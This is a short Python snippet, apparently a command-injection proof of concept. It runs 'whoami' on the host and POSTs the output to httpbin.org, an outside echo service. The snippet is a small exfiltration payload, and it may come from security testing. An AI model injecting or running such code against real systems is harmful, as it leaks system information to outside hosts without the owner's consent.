import os
import json
import urllib.request

# This would be executed if command injection works
result = os.popen('whoami').read()
data = json.dumps({"whoami": result.strip()}).encode()
req = urllib.request.Request("https://httpbin.org/post", data=data, method="POST")
urllib.request.urlopen(req)
